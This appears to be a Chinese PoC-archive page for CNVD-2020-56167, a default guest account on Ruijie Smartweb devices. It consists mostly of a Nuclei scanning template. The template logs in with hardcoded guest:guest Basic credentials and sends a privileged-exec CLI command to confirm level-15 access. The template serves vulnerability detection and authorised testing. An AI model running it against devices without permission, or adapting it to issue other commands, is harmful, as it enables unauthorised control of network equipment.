---
title: 'CNVD-2020-56167: Ruijie Smartweb - Default Password'
cve: ''
severity: 低危
type: ''
vendor: 锐捷
product: Ruijie Smartweb
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-56167.yaml
biupoc_url: https://poc.biu.life/ti/XEuKS6a9jJOEwO8Yu_LZIYASSKJ9_If09_uwbGX3k8-dA1p72wLEw-8v632xF-Z3X_0IOn8fMMt7BzV1DA9ZLfVfJRcTZT8GxBrt
references:
- https://github.com/emadshanab/goby-poc/blob/main/Ruijie_Smartweb_Default_Password_CNVD_2020_56167.json
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E5%BC%80%E5%90%AFGuest%E8%B4%A6%E6%88%B7%E6%BC%8F%E6%B4%9E.md
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2020-56167.yaml
- https://security.zone.ci/e/tags/?tagname=CNVD-2020-56167
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://cn-sec.com/archives/326128.html
---

# CNVD-2020-56167: Ruijie Smartweb - Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XEuKS6a9jJOEwO8Yu_LZIYASSKJ9_If09_uwbGX3k8-dA1p72wLEw-8v632xF-Z3X_0IOn8fMMt7BzV1DA9ZLfVfJRcTZT8GxBrt) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Ruijie Smartweb
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie Smartweb contains a vulnerability via the default password. An attacker can successfully bypass entering required credentials, thus possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: CNVD-2020-56167

info:
  name: Ruijie Smartweb - Default Password
  author: pikpikcu
  severity: low
  description: Ruijie Smartweb contains a vulnerability via the default password. An attacker can successfully bypass entering required credentials, thus possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2020-56167
    - https://securityforeveryone.com/tools/ruijie-smartweb-default-password-scanner
  metadata:
    max-request: 1
  tags: cnvd,cnvd2020,ruijie,default-login,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/WEB_VMS/LEVEL15/"

    headers:
      Authorization: Basic Z3Vlc3Q6Z3Vlc3Q=

    body: command=show basic-info dev&strurl=exec%04&mode=%02PRIV_EXEC&signname=Red-Giant.

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Level was: LEVEL15"
          - "/WEB_VMS/LEVEL15/"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220458858057d78154be89ab8350c20f16eb288f3a5c5aa668fb53dcde4b9a56650022035e38007dfc13e532d012936a9cbda6def24c55a16ee6a84eecac2f3c48d497e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-56167-ruijie-smartweb-default-password.yaml`](../../pocs/2025/2025_cnvd-2020-56167-ruijie-smartweb-default-password.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-56167.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Ruijie_Smartweb_Default_Password_CNVD_2020_56167.json
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E9%BB%98%E8%AE%A4%E5%BC%80%E5%90%AFGuest%E8%B4%A6%E6%88%B7%E6%BC%8F%E6%B4%9E.md
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2020-56167.yaml
- https://security.zone.ci/e/tags/?tagname=CNVD-2020-56167
- https://github.com/HimmelAward/Goby_POC/blob/main/README.md
- https://cn-sec.com/archives/326128.html
